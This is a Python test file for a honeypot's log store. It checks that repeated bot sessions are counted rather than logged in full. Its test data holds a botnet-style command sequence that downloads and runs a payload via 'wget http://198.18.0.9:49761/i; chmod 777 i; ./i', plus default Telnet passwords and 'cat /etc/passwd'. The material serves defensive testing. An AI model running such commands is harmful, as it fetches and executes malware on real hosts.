"""One loud attacker must not fill the log of the day."""
import io
import json
import os
import subprocess
import sys
import tempfile
import time
import unittest
from contextlib import redirect_stdout

import helper  # noqa: F401  (finds room22)
from room22 import story
from room22.vault import Vault

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
WAVE = ['start', 'enable', 'config terminal', 'system', 'linuxshell', 'su', 'sh', 'cd /tmp; rm -rf i; wget http://198.18.0.9:49761/i; chmod 777 i; ./i']


class Crowd(unittest.TestCase):
    ROOM = 200_000                                          # 10 kB for one network

    def setUp(self):
        d = tempfile.TemporaryDirectory()
        self.addCleanup(d.cleanup)
        self.d, self.n = d.name, 0
        self.v = Vault(self.d, {'events_per_day': self.ROOM})

    def visit(self, ip, commands=(), person=None, close=True, word='x', telnet=False, ok=None, url=''):
        self.n += 1
        id_ = '%010x' % self.n
        say = lambda ev, **k: self.assertTrue(self.v.take(json.dumps({'k': 'event', 't': time.time(), 'ev': ev, 'id': id_, 'ip': ip, **k})))
        say('knock', client='telnet' if telnet else 'SSH-2.0-Go', hassh=None)
        say('login', user='root', password=word, ok=bool(commands) if ok is None else ok, **({'by': 'telnet'} if telnet else {}))
        for c in commands:
            say('command', text=c, n=1)
        if url:
            say('url', url=url, tool='busybox wget', name='i')
        if person is not None:
            say('person', yes=person, why='typed')
        if commands:
            self.v.take(json.dumps({'k': 'cast', 'id': id_, 'head': {'version': 2, 'room22': {'ip': ip, 'person': person}}, 'frames': [[1, 'm', c] for c in commands] + [[2, 'o', 'x']]}))
        if close:
            say('close', seconds=1, commands=len(commands), tries=1, why='left')
        return id_

    def log(self, end=True):
        if end:
            self.v.close()
        with open([e.path for e in os.scandir(self.d) if e.name.startswith('events-')][0], encoding='utf-8') as f:
            return [json.loads(x) for x in f]

    def casts(self):
        return {f[:10] for _, _, fs in os.walk(self.d + '/casts') for f in fs}

    def test_a_wave(self):
        many = [self.visit('198.51.100.%d' % (i % 3), WAVE) for i in range(150)]
        quiet = self.visit('203.0.113.9', ['uname -a'])
        new = self.visit('198.51.100.1', [*WAVE, 'cat /etc/passwd'])
        person = self.visit('198.51.100.2', WAVE, person=True)
        silent = self.visit('198.51.100.2')
        log = self.log()
        written = {i: [e['ev'] for e in log if e.get('id') == i] for i in (many[0], many[-1], quiet, new, person, silent)}
        whole = ['knock', 'login', *['command'] * len(WAVE), 'close']
        self.assertEqual(written[many[0]], whole)
        self.assertEqual(written[many[-1]], [])
        self.assertEqual(written[quiet], ['knock', 'login', 'command', 'close'])
        self.assertEqual(written[new], [*whole[:-1], 'command', 'close'])               # all of it, also what came before the new thing
        self.assertEqual(written[person], [*whole[:-1], 'person', 'close'])
        self.assertEqual(written[silent], [])
        more = [e for e in log if e['ev'] == 'repeat']
        full = len({e['id'] for e in log if 'id' in e})
        self.assertEqual(sum(e['visits'] for e in more) + full, 154)                    # nobody is forgotten
        self.assertEqual(sum(e['commands'] for e in more), (sum(e['visits'] for e in more) - 1) * len(WAVE))
        self.assertEqual({e['ip'] for e in more}, {'198.51.100.%d' % i for i in range(3)})
        self.assertLess(self.v.used, self.ROOM / 6)
        self.assertLess(len(self.casts() & set(many)), 20)
        self.assertLessEqual({quiet, new, person}, self.casts())

    def test_nothing_changes_on_a_normal_day(self):
        self.v = Vault(self.d)
        ids = [self.visit('198.51.100.%d' % (i % 3), WAVE[:3]) for i in range(20)] + [self.visit('203.0.113.7', close=False)]
        log = self.log()
        self.assertEqual([sum(e.get('id') == i for e in log) for i in ids], [6] * 20 + [2])
        self.assertNotIn('repeat', {e['ev'] for e in log})

    def test_twenty_recordings_of_a_script(self):
        self.v = Vault(self.d)
        same = [self.visit('198.51.100.%d' % i, WAVE) for i in range(25)]
        person = self.visit('198.51.100.7', WAVE, person=True)
        self.assertEqual(self.casts(), {*same[:20], person})
        self.assertEqual(sum(e['ev'] == 'close' for e in self.log()), 26)               # the list of commands is there for all

    def test_the_telnet_door_counts_sooner(self):
        """A normal day with room for everybody. Still only the new things are written down."""
        self.v = Vault(self.d)
        knock = lambda ip, word='1234', **k: self.visit(ip, word=word, telnet=True, **k)
        first = [knock('198.51.100.%d' % (i % 2)) for i in range(6)]
        tired = [knock('198.51.100.%d' % (i % 2)) for i in range(40)]
        word = knock('198.51.100.1', 'xc3511')
        again = knock('198.51.100.0', 'xc3511')
        inside = [knock('198.51.100.1', 'xc3511', commands=WAVE, url='http://198.18.0.9:%d/i' % (49000 + i)) for i in range(9)]
        other = knock('198.51.100.1', 'xc3511', commands=WAVE, url='http://198.18.0.77/i')
        neighbour = [knock('198.51.100.8', 'xc3511', commands=WAVE, url='http://198.18.0.9/i') for i in range(6)]
        person = knock('198.51.100.1', 'xc3511', commands=WAVE, person=True)
        ssh = [self.visit('198.51.100.1') for _ in range(30)]
        log = self.log()
        there = {e.get('id') for e in log}
        self.assertLessEqual({*first, word, *inside[:2], other, *neighbour[:3], person, *ssh}, there)          # SSH stays as it was
        self.assertFalse(there & {*tired, again, *inside[2:], *neighbour[3:]})
        more = [e for e in log if e['ev'] == 'repeat']
        self.assertEqual([sum(e[k] for e in more) for k in ('visits', 'tries', 'telnet', 'in')], [40 + 1 + 7 + 3] * 3 + [7 + 3])
        self.assertEqual([e['ev'] for e in log if e.get('id') == word], ['knock', 'login', 'close'])
        self.assertLessEqual({inside[0], other, person}, self.casts())
        self.v = Vault(self.d)                                # started again: it still knows who came
        late = [knock('198.51.100.1', 'xc3511') for _ in range(3)]
        self.assertFalse({e.get('id') for e in self.log()} & set(late[1:]))

    def test_what_somebody_sent_who_never_got_in(self):
        """A web browser or a scanner on the Telnet door is new once. A password, or a program that repeats the same codes, is not."""
        self.v = Vault(self.d)
        def heard(first):
            self.n = getattr(self, 'n', 0) + 1
            for ev, more in (('knock', dict(client='telnet', hassh=None)), ('login', dict(user='root', password='x', ok=False, by='telnet')), ('heard', dict(bytes=len(first), first=first)), ('close', dict(seconds=3, why='never got in'))):
                self.v.take(json.dumps({'k': 'event', 'ev': ev, 'id': '%010x' % (0xabc0000000 + self.n), 'ip': '198.51.100.7', 't': time.time(), **more}))
            return '%010x' % (0xabc0000000 + self.n)
        first = [heard('\\xff\\xfc\\x01root\\x0d\\x0aword0\\x0d\\x0a') for _ in range(3)]
        same = [heard('\\xff\\xfc\\x01' * (i % 60) + 'root\\x0d\\x0aword%d\\x0d\\x0a' % i) for i in range(150)]
        web = [heard('GET / HTTP/1.1\\x0d\\x0aHost: %d' % i) for i in range(4)]
        there = {e.get('id') for e in self.log()}
        self.assertLessEqual({*first, web[0]}, there)
        self.assertFalse(there & {*same, *web[1:]})

    def test_a_long_list_of_passwords(self):
        """The first ones are new, but somebody with a dictionary does not get the whole log."""
        self.v = Vault(self.d)
        for i in range(2300):
            self.visit('198.51.100.7', word='pass%d' % i, telnet=True)
        log = self.log()
        self.assertEqual(sum(e['ev'] == 'login' for e in log), 2000)
        self.assertEqual(sum(e['tries'] for e in log if e['ev'] == 'repeat'), 300)

    def test_new_things_have_an_end_too(self):
        """Somebody who types something else each time gets twice the room, not more."""
        for i in range(200):
            self.visit('198.51.100.7', ['echo ' + ''.join(chr(97 + i // 26 ** k % 26) for k in range(3)) + ' x' * 40])
        self.log()
        self.assertLess(self.v.used, 2.4 * self.ROOM / 20)

    def test_the_last_quarter_is_for_others(self):
        for i in range(400):
            self.visit('198.18.%d.9' % (i % 40), WAVE)
        before = self.v.used
        late = self.visit('203.0.113.9', ['id', 'w'])
        log = self.log()
        self.assertLess(before, self.ROOM * .8)
        self.assertEqual([e['ev'] for e in log if e.get('id') == late], ['knock', 'login', 'command', 'command', 'close'])
        self.assertNotIn('log-full', {e['ev'] for e in log})

    def test_a_restart_remembers(self):
        for i in range(40):
            self.visit('198.51.100.7', WAVE)
        self.v.close()
        spent, used, casts = dict(self.v.crowd.spent), self.v.used, self.v.cast_used
        self.v = Vault(self.d, {'events_per_day': self.ROOM})
        self.v.today()
        self.assertEqual((self.v.used, self.v.cast_used), (used, casts))
        self.assertAlmostEqual(self.v.crowd.spent['198.51.100'], spent['198.51.100'], delta=300)
        again = [self.visit('198.51.100.7', WAVE) for _ in range(3)]
        self.assertFalse({e.get('id') for e in self.log()} & set(again[1:]))

    def test_the_program_says_goodbye(self):
        """systemd stops the storage program. The counts still go on the disk."""
        r, w = os.pipe()
        code = 'import sys; sys.path.insert(0, %r); from room22 import lock, vault; lock.lock = lambda *_: None; vault.run(%r, {"events_per_day": %d}, %d)' % (ROOT, self.d, self.ROOM, r)
        p = subprocess.Popen([sys.executable, '-W', 'ignore', '-c', code], pass_fds=[r])
        os.close(r)
        sent, self.v.take = [], lambda line: sent.append(line) or True
        for i in range(60):
            self.visit('198.51.100.7', WAVE)
        for x in sent:
            os.write(w, x.encode() + b'\n')
        for _ in range(100):
            time.sleep(.1)
            if len(self.casts()) >= 6:
                break
        time.sleep(1)
        p.terminate()
        self.assertEqual(p.wait(10), 0)
        os.close(w)
        self.assertGreater(sum(e['visits'] for e in self.log(False) if e['ev'] == 'repeat'), 40)

    def log_lines(self, what):
        out = io.StringIO()
        with redirect_stdout(out):
            what(self.d)
        return out.getvalue()

    def test_you_see_it(self):
        for i in range(60):
            self.visit('198.51.100.7', WAVE)
        self.v.close()
        self.assertRegex(self.log_lines(story.visits), r'198\.51\.100\.7 came \d\d times more and did nothing new \(\d\d times inside\)')
        self.assertRegex(self.log_lines(story.report), r'Only counted, all repeats +\d\d\n')
        self.assertIn('FULL', story.told({'ev': 'log-full'}))


if __name__ == '__main__':
    unittest.main()
